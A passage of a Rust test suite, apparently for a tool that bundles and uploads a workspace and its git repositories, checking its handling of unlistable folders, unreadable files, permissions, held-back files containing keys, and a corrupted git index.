        // Somebody presses "Continue", and the disk is well again.
        world.can_list_again();
        world.work("shed/b/c.txt", "new\n");
        assert!(copying.look_again().unwrap());
        sent.rest(&world, &mut copying).await;
        assert_eq!(copying.missing().files, 0);
        if let Some(root) = sent.arrives_well(&told(&copying)) {
            assert_eq!(there(&root, "shed/b/c.txt"), "new\n");
        }
    }
}

#[tokio::test]
async fn a_folder_that_cannot_be_listed_before_the_first_bundle_is_named() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    world.cannot_list("shed/b", &no_list("shed/b"));
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("shed/b/c.txt") && sent.has("shed/a.txt"));
    assert_eq!(why_of(&copying, "shed/b"), Some(StayedWhy::Unlisted));
    assert_eq!(copying.missing().files, 1);
    sent.arrives_well(&told(&copying));
}

/// Its refs would not fit to its objects.
#[tokio::test]
async fn a_history_of_which_a_part_cannot_be_listed_does_not_stay_as_a_half() {
    for folder in ["shop/.git/refs", "shop/.git/objects", "shop/.git"] {
        let world = project();
        let mut copying = world.begin_files(&choice()).await;
        let mut sent = Sent::default();
        assert!(sent.next(&world, &mut copying).await);
        world.cannot_list(folder, &no_list(folder));
        sent.rest(&world, &mut copying).await;
        assert!(copying.missing().files > 0, "{folder}");
        if let Some(root) = sent.arrives_well(&told(&copying)) {
            assert!(!is_there(&root, "shop/.git"), "{folder}");
            assert_eq!(there(&root, "shop/a.txt"), "changed\n");
        }
    }
}

/// The disk gave an error after some of its names, so nothing looks strange but its words.
#[tokio::test]
async fn a_history_of_which_one_file_is_missing_in_the_list_does_not_come() {
    for is_object in [true, false] {
        let world = project();
        let mut copying = world.begin_files(&choice()).await;
        if is_object {
            let head = world.git("shop", &["rev-parse", "HEAD"]);
            let object = format!("shop/.git/objects/{}*", &head[..2]);
            world.hides(&object, &no_list("shop/.git/objects"));
        } else {
            // Git itself says nothing of these.
            world.work("shop/.git/lfs/objects/large", "large\n");
            world.hides("shop/.git/lfs*", &no_list("shop/.git"));
        }
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert!(sent.has("shop/a.txt") && !sent.has_below("shop/.git/"));
        assert!(copying.missing().files > 0);
        sent.arrives_well(&told(&copying));
    }
}

#[tokio::test]
async fn the_files_of_a_repository_that_cannot_be_listed_at_all_stay() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.cannot_list("shop", &no_list("shop"));
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shop"), Some(StayedWhy::Unlisted));
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shop/a.txt"), "changed\n");
        // The check there needs what git says here.
        assert!(!is_there(&root, "shop/.git"));
    }
}

fn set_rights(world: &World, path: &str, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    let rights = std::fs::Permissions::from_mode(mode);
    std::fs::set_permissions(world.workspace.join(path), rights).unwrap();
}

#[tokio::test]
async fn what_was_agreed_and_cannot_be_read_any_more_is_asked_about() {
    // Root can read everything.
    if unsafe { libc::geteuid() } == 0 {
        return;
    }
    for is_first in [true, false] {
        let world = project();
        let mut copying = world.begin_files(&choice()).await;
        let mut sent = Sent::default();
        if !is_first {
            assert!(sent.next(&world, &mut copying).await);
        }
        set_rights(&world, "shed/b", 0);
        set_rights(&world, "shed/a.txt", 0);
        sent.rest(&world, &mut copying).await;
        set_rights(&world, "shed/b", 0o755);
        assert_eq!(copying.missing().files, 2, "{is_first}");
        assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::Gone));
        assert_eq!(why_of(&copying, "shed/b"), Some(StayedWhy::Unlisted));
        sent.arrives_well(&told(&copying));
    }
}

// ── what the program in the system hears ─────────────────────────────────────

#[tokio::test]
async fn what_only_its_owner_can_read_is_so_there_too() {
    use std::os::unix::fs::MetadataExt;
    let world = project();
    world.work("shed/private.txt", "mine\n");
    set_rights(&world, "shed/private.txt", 0o600);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        let mode = |path: &str| {
            let path = root.path().join("there/workspace").join(path);
            path.metadata().unwrap().mode() & 0o077
        };
        assert_eq!(mode("shed/private.txt"), 0);
        assert_ne!(mode("shed/a.txt"), 0);
    }
}

#[tokio::test]
async fn what_was_said_to_be_gone_is_not_said_again() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    std::fs::remove_file(world.workspace.join("shed/b/c.txt")).unwrap();
    sent.rest(&world, &mut copying).await;
    let before = sent.0.len();
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.0.len(), before);
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn at_the_end_only_that_is_named_which_the_last_look_has_found() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let beans = world.workspace.join("list.txt");
    std::fs::rename(&beans, world.home.join("away")).unwrap();
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    assert_eq!(copying.missing().files, 1);
    std::fs::rename(world.home.join("away"), &beans).unwrap();
    assert!(sent.next(&world, &mut copying).await);
    assert_eq!(copying.missing().files, 0);
    sent.arrives_well(&told(&copying));
}

#[tokio::test]
async fn after_continue_it_is_looked_as_often_as_before() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/a.txt", "two\n");
    sent.rest(&world, &mut copying).await;
    assert_eq!(sent.0.len(), 2);
    world.work("shed/a.txt", "three\n");
    // As often as it goes: nothing more is looked for.
    assert!(!sent.next(&world, &mut copying).await);
    assert!(copying.look_again().unwrap());
    assert!(sent.next(&world, &mut copying).await);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert_eq!(there(&root, "shed/a.txt"), "three\n");
    }
}

#[tokio::test]
async fn a_file_that_was_held_back_is_named_in_every_later_look() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    world.work("shed/a.txt", format!("token = {}\n", a_key()));
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    for _ in 0..2 {
        assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::HasKey));
        world.work("list.txt", format!("{} beans\n", sent.0.len()));
        assert!(copying.look_again().unwrap());
        sent.rest(&world, &mut copying).await;
    }
    assert_eq!(why_of(&copying, "shed/a.txt"), Some(StayedWhy::HasKey));
    assert!(!sent.has("shed/a.txt"));
}

/// The look had found nothing in it, and still does: it was changed without a trace.
#[tokio::test]
async fn a_key_that_only_the_reading_has_found_is_named_in_the_next_look() {
    let world = project();
    let key = format!("token = {}\n", a_key());
    world.work("shed/note.txt", "x".repeat(key.len()));
    world.write("key", &key);
    let swap = format!(
        "S=$(mktemp -d \"$H/other.XXXXXX\"); cp -a . \"$S\"; cat '{}' >\"$S/shed/note.txt\"
         touch -r shed/note.txt \"$S/shed/note.txt\"; cd \"$S\"",
        world.claude.join("key").display()
    );
    world.before_tar(&swap, true);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(world.home.join("was-there").exists() && !sent.has("shed/note.txt"));
    assert_eq!(why_of(&copying, "shed/note.txt"), Some(StayedWhy::HasKey));
}

/// The program says for which repository, and one item that the app cannot read would hide what
/// became of all of them.
#[tokio::test]
async fn that_a_history_could_not_be_put_in_its_place_can_be_read() {
    let world = project();
    let mut copying = world.begin_files(&choice()).await;
    // An index that no git can read, with the size and the time of the right one.
    let spoil = "S=$(mktemp -d \"$H/other.XXXXXX\"); cp -a . \"$S\"; \
        tr '\\000-\\377' x <shop/.git/index >\"$S/shop/.git/index\"; \
        touch -r shop/.git/index \"$S/shop/.git/index\"; cd \"$S\"";
    world.before_tar(spoil, false);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    let Some((root, items)) = sent.arrive(&told(&copying)) else {
        return;
    };
    // Without its history it is not what was seen here, so it comes under another name.
    assert!(is_there(&root, "shop-desktop/a.txt"));
    assert!(!is_there(&root, "shop-desktop/.git"));
    let said = json!({"items": items, "next": null});
    let said: super::super::client::Items = serde_json::from_value(said).unwrap();
    let came: Vec<_> = said
        .items
        .into_iter()
        .map(super::super::run::Came::of)
        .collect();
    assert_eq!(came.len(), 3);
    for one in came {
        let lost = one.history.map(|lost| (lost.repository, lost.why));
        let is_shop = one.name == "shop";
        assert_eq!(
            lost,
            is_shop.then(|| ("shop".to_string(), "git".to_string()))
        );
    }
}
